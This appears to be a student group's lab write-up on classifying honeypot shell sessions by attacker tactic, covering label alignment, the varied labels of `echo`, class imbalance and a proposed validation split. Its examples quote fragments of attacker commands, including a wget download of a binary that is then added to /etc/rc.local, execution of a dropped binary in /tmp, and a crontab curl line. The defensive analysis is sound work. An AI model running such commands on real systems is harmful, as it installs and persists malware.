# Lab 4 - Answers and notes

`[PDF §...]` marks assignment questions (wording may be shortened). `[Our note]` marks additional discussion. Pending answers are explicitly marked; *Draft* marks answers whose numbers come from a check outside the notebook and still have to be reproduced by notebook cells. Run numbers match `logbook.md`. Word = element of `session.split()`; token = model sub-word unit. NMY = Not Malicious Yet; DE = Defense Evasion. Session indices are 0-based positions in the json list (`train[8]`); the notebook also prints the 1-based row.

**Status:** Task 1.1 is executed in `lab4.ipynb` (counts, alignment diagnosis, words per tactic, ECDF). Tasks 1.2 and 1.3 are drafted below; their cells, the label repair and the validation split are not yet in the notebook. Tasks 2-4 pending.

**Knowledge assumptions (global):** words are defined by `session.split()`, as the assignment requires. Every modelling, preprocessing and selection decision uses the training partition and the validation split carved out of `train.json`. `test.json` is only described (distributions, lengths) until the frozen evaluation of Task 3E. Seed 42 throughout.

## Task 1 - Look at the sessions and labels

### 1. Counts, distributions and alignment

**[PDF §5.1] Count sessions, words and tactics; plot words per tactic and the ECDF of words per session; check word/label alignment.**

| File | Sessions | Words | Labels | Tactics | Aligned sessions | Aligned words | Mismatched sessions |
| --- | --- | --- | --- | --- | --- | --- | --- |
| train.json | 251 | 11,471 | 11,475 | 7 | 247 | 11,294 | 4 |
| test.json | 108 | 6,197 | 6,197 | 7 | 108 | 6,197 | 0 |

Words per tactic, aligned sessions only (as in the notebook plot):

| Tactic | Train | Train % | Test | Test % |
| --- | --- | --- | --- | --- |
| Discovery | 5,992 | 53.1 | 3,307 | 53.4 |
| Execution | 3,103 | 27.5 | 1,568 | 25.3 |
| Persistence | 1,133 | 10.0 | 683 | 11.0 |
| Impact | 312 | 2.8 | 133 | 2.1 |
| Defense Evasion | 281 | 2.5 | 218 | 3.5 |
| Not Malicious Yet | 264 | 2.3 | 212 | 3.4 |
| Other | 209 | 1.9 | 76 | 1.2 |

The tactic proportions are almost identical in train and test: Discovery covers half of the words, Execution a quarter, and four tactics stay below 3.5% each.

Words per session (all sessions):

| Statistic | Train | Test |
| --- | --- | --- |
| Minimum | 2 | 2 |
| 25th percentile | 8 | 11.8 |
| Median | 17 | 23.5 |
| Mean | 45.7 | 57.4 |
| 75th percentile | 68.5 | 86 |
| 90th percentile | 147 | 166.4 |
| Maximum | 224 | 224 |

Session lengths are heavy-tailed: the mean is about 2.7 times the median and 10% of the training sessions exceed 147 words. The ECDF (log scale) shows test sessions somewhat longer than training sessions at every quartile, with the same maximum of 224 words.

**[PDF §5.1] Alignment issues.** All test sessions are aligned. Four training sessions have a different number of words and labels:

| Index (row) | Words | Labels | Cause |
| --- | --- | --- | --- |
| 8 (9) | 15 | 17 | `cut -d   -f 4-`: three consecutive spaces (a quoted space delimiter lost its quotes) |
| 83 (84) | 48 | 50 | `echo -e "*/30 * * * *   (curl ...`: crontab line with three consecutive spaces |
| 106 (107) | 46 | 47 | the same crontab script as 83, with two consecutive spaces |
| 124 (125) | 68 | 67 | `;\xa0done`: a non-breaking space inside a `for ... done` loop |

**[Our note] Where does the alignment break?** The labels were produced with `session.split(" ")` (single ASCII space): `len(session.split(" ")) == len(label)` holds for 251/251 training and 108/108 test sessions. `split()` collapses runs of spaces, so it drops the empty strings that `split(" ")` keeps (each with its own label), and it also splits on the non-breaking space, which `split(" ")` ignores.

**[Our note] Proposed repair (not yet in the notebook).** Pair each label with its `split(" ")` piece, then re-split every piece with `split()`; each resulting word inherits the label of its piece. Empty pieces disappear and `;\xa0done` becomes `;` + `done`, both labelled Defense Evasion. The result matches `session.split()` for every session, removes 5 labels attached to empty strings and duplicates 1, and changes the tactic of no word: train becomes 251 sessions and 11,471 labelled words. We prefer this to dropping the 4 sessions, which would lose 177 words, including Defense Evasion words in two of them. Until the group adopts it, the notebook counts tactics on aligned sessions only.

### 2. The echo command

**[PDF §5.2] Count the labels of `echo`; show an example labelled Persistence and one labelled Execution.** *Draft (repaired labels).*

| Tactic | Train | Test |
| --- | --- | --- |
| Persistence | 104 | 59 |
| Execution | 39 | 32 |
| Discovery | 31 | 26 |
| Not Malicious Yet | 8 | 6 |
| Impact | 6 | 0 |
| Other | 4 | 0 |
| Defense Evasion | 0 | 1 |
| Total | 192 | 124 |

Shortest training examples (`>>` marks the word):

- **Persistence**, `train[56]` (17 words): `... wget http://.../TF8899 ; $ nohup TF8899 & >>echo ./TF8899& >> /etc/rc.local ; exit ;`. `echo` appends the launch command to a boot script.
- **Execution**, `train[181]` (10 words): `chmod 777 /tmp/.xs/daemon.i686.mod ; /tmp/.xs/daemon.i686.mod ; >>echo -n test ;`. `echo` follows the execution of the dropped binary.
- **Discovery** (additional), `train[67]` (16 words): `>>echo -e \x79\x65\x73... ; cat $SHELL || dd if=$SHELL ...`. `echo` prints an encoded string, apparently to probe whether the shell is real.

**[PDF §5.2] Why might the same command receive different labels in context?** *Draft.*

`echo` has no intent of its own: it only prints. Its tactic is the goal of the command it belongs to, which depends on its argument, on where the output goes (a redirection to `/etc/rc.local` makes it Persistence) and on the surrounding commands. The labels also appear to be assigned per command segment: flags, arguments and separators inherit the tactic of their segment. For example, `;` is labelled Discovery 51%, Execution 33% and Persistence 5% of the time in the training split.

**[PDF §5.2] What does this imply for a word-only classifier?** *Draft.*

A classifier that sees only the word can at best assign each word its most frequent tactic. On the training split this lookup reaches 78.1% word accuracy, measured in-sample and therefore optimistic, and 51.9% on `echo` (156 occurrences). The ambiguity concentrates on the most frequent words: 169 of the 805 distinct words carry more than one tactic, but they cover 70.5% of the word occurrences (`;`, `|`, `echo`, `LC_ALL=C`, `cd`, `rm`, `&&`, `chmod`, `>`). Separators and generic commands can only be labelled from context, which motivates a contextual encoder over the whole session. This lookup trains no model and spends no run (PDF §4).

### 3. Imbalance, rare tactics and session lengths

**[PDF §5.3] How do imbalance, rare tactics and session lengths affect the split and the choice of metrics? How do we handle labels absent from a partition?** *Draft (repaired labels; proposed split).*

| Tactic | Train sessions | Validation words | Validation sessions | Test sessions |
| --- | --- | --- | --- | --- |
| Discovery | 107 | 979 | 20 | 56 |
| Execution | 128 | 568 | 26 | 48 |
| Persistence | 61 | 250 | 13 | 24 |
| Impact | 23 | 57 | 6 | 8 |
| Defense Evasion | 31 | 53 | 6 | 21 |
| Not Malicious Yet | 44 | 66 | 9 | 24 |
| Other | 16 | 18 | 3 | 5 |

"Train sessions" counts sessions of the whole `train.json` containing the tactic; the validation columns use the proposed split.

- **Imbalance.** Discovery accounts for just over half of the words in the aligned training data, followed by Execution and, at some distance, Persistence. Defense Evasion, Not Malicious Yet, Impact and Other each account for less than 3%. We expect the model to learn the common tactics more easily and to be less reliable on the rarer ones. We will check this with the per-tactic results.
- **Split.** We will use a fixed, stratified split of `train.json` at the session level. Each session stays together, and we stratify by the rarest tactic it contains to keep the natural imbalance while giving rare tactics a chance to appear in both partitions. The proposed split still gives Other only 18 validation words across 3 sessions, so a single session can change its score substantially. We will use training and validation for our decisions and keep `test.json` for the final evaluation.
- **Session length.** The ECDF of words per session shows a long tail, so we will also check how long sessions are distributed between training and validation. The 512-token limit includes special tokens, and the number of tokens depends on the tokenizer. In Task 2 we will plot an ECDF of the token counts before truncation for each tokenizer and quantify how many sessions exceed the limit. Our simplest starting point is to truncate the end of inputs that are too long. We will report how many sessions are affected and what share of words receives a prediction.
- **Metrics and absent labels.** We will use word-level macro-F1 as the main validation metric and report per-tactic precision, recall, F1 and support. Accuracy gives an overall reference, but predicting Discovery everywhere already gives about 53% training accuracy. We will also report session fidelity and word coverage, since long sessions contribute more words to the overall scores. We fix the label set from `train.json` and check that every tactic has training examples. If the split leaves a tactic out of training, we will revisit the split using `train.json` and flag any remaining gap. If a tactic is absent from an evaluation partition, we report its support as zero and leave it out of that partition's macro average. A tactic present in the reference labels that the model never predicts receives zero recall and F1, with precision set to zero using `zero_division=0`.

### [Our note] Data quality checks

Neither file contains empty sessions or duplicate session strings, and no session string appears in both files. Near-duplicates do exist: `train[83]` and `train[106]` are the same crontab script with a different schedule. Exact-match checks therefore do not exclude overlap between partitions.

### [PDF §3] How is the validation set created?

*Proposed, not yet in the notebook.* An 80/20 split of `train.json` at the session level, with `random_state=42`, stratified on the rarest tactic present in each session. With the repaired labels this gives 200 training and 51 validation sessions (9,480 and 1,991 words), and all 7 tactics appear in validation. Splitting by session keeps every word of a session, and therefore its context, in a single partition. Model selection uses validation only.

**[Our note] Why stratify.** The course NER notebook uses a random 80/20 split with `random_state=42`. On our data, the same random split leaves Other with 1 validation session (5 words); over 200 random seeds, 5 splits miss at least one tactic entirely. Stratifying on the rarest tactic guarantees every tactic in validation and gives Other 3 sessions.

**[PDF §3] Limitations of the small dataset and rare tactics.** 251 labelled sessions leave about 50 for validation, so per-tactic validation scores for Other, Impact and Defense Evasion rest on 3-6 sessions each. Session-level splitting does not separate near-duplicate scripts: with the proposed split `train[83]` is in validation while its twin `train[106]` is in training, which can make validation optimistic. The same can happen between `train.json` and `test.json`.

### [Our note] Decisions still open

- Adopt the label repair in the notebook (Task 1.1 still counts aligned sessions only).
- Add the validation split to the shared data cell, then the Task 1.2 and 1.3 cells, so that every *Draft* number above comes from an executed cell.
- Task 3 environment: `transformers` is not installed in the local `.venv`; `DEVICE` does not accept `"mps"` (Apple GPU); on Colab, results go to `outputs/` (gitignored) or to Drive.

## Task 2 - Tokenization and information loss

**[PDF §6.1] Tokenize `cat`, `shell`, `echo`, `top`, `chpasswd`, `crontab`, `wget`, `busybox`, `grep` with both tokenizers. Which words are split and why might the tokenizers differ? Is a lower token count alone evidence of a better representation?** *Pending.*

**[PDF §6.2] Tokens per session (average, maximum), tokens per word and sessions above 512 tokens, without truncation and with special tokens counted consistently. Longest session: words, token counts and unknown tokens.** *Pending.*

**[PDF §6.3] Words truncated to 30 characters: words vs tokens per session, fraction of words affected, sessions above 512 tokens before and after. What information may truncation discard? Can an unknown token conceal information even when the sequence is short?** *Pending.*

**[PDF §6.4] Word-length policy (maximum 512 tokens including special tokens): sessions and labelled words affected by sequence truncation in each partition, which words are excluded and what the results represent.** *Pending.*

## Task 3 - Training and evaluating tactic classifiers

**[PDF §7] Shared evaluation protocol: training-label alignment policy, masking of special and padding tokens, check on a split word; first-token word-level scoring; accuracy, macro precision/recall/F1, per-tactic F1 and support, session fidelity and coverage; seeds and settings.** *Pending.*

### Task 3A - A pre-trained language model

**[PDF §7.1] Learning rate, batch size, epochs, early stopping and class-imbalance treatment for `bert-base-uncased`.** *Pending.*

**[PDF §7.1] Does accuracy tell the same story as macro-F1 and per-tactic scores? Which tactics are difficult, and how do support and session context explain the errors?** *Pending.*

**[PDF §7.1] A labelled session with word-level predictions and analysis of specific errors.** *Pending.*

### Task 3B - What does pre-training contribute?

**[PDF §7.2] Prediction before training: how will BERT from scratch compare with pre-trained BERT, and why?** *Pending.*

**[PDF §7.2] What do the validation results support about using a pre-trained model?** *Pending.*

### Task 3C - Does code pre-training help?

**[PDF §7.3] Does `microsoft/unixcoder-base` improve validation performance over BERT, overall and per tactic? Relation to Task 2. Can this comparison isolate the effect of the pre-training corpus from tokenization, architecture or training?** *Pending.*

### Task 3D - How much of the model must be updated?

**[PDF §7.4] Full fine-tuning vs last two encoder layers + head vs head only: trainable and total parameters, training time, validation metrics, device; check of the parameters that receive gradients.** *Pending.*

**[PDF §7.4] How do performance and cost change? Are the differences worth the extra trainable parameters? What limits a timing comparison?** *Pending.*

### Task 3E - Final evaluation and verdict

**[PDF §7.5] Selection criterion and frozen configuration; test metrics, per-tactic support and F1, session fidelity and coverage.** *Pending.*

**[PDF §7.5] What did pre-training, model choice and freezing contribute? Validation vs test, uncertainty from the small test set, rare tactics, truncation and similar sessions. Which configuration for Task 4, and why?** *Pending.*

## Task 4 - From predictions to security analysis

**[PDF §8] Inference on `cyberlab.csv`: session and word coverage, effect of truncation.** *Pending.*

**[PDF §8.1] Predicted tactics for `cat`, `grep`, `echo`, `rm`; one session per observed command-tactic pair, with plausibility in context. Was a context-aware encoder useful?** *Pending.*

**[PDF §8.2] Fingerprints (ordered sequence of predicted tactics): IDs by first appearance, timestamp and timezone parsing, sessions per fingerprint per day, plot of date vs fingerprint ID.** *Pending.*

**[PDF §8.3] Which fingerprints recur or show bursts? What might a burst suggest, and what further evidence would be needed to call it a campaign (collection effects, prediction errors, truncated sessions sharing a partial fingerprint)?** *Pending.*

## Logbook and submission

The current logbook lists **0 runs** (budget ~12). Tasks 1-2, evaluation of saved models and inference use no budget.

- [ ] Report `groupID_lab4.pdf`, maximum 10 pages, with approach, decisions, experiments and results.
- [ ] Experiment logbook, separate or appendix (outside the page limit).
- [ ] Executed, rerunnable notebook(s) as `.ipynb` and HTML, with settings and seeds documented.
- [ ] Final package `groupID_lab4.zip`.
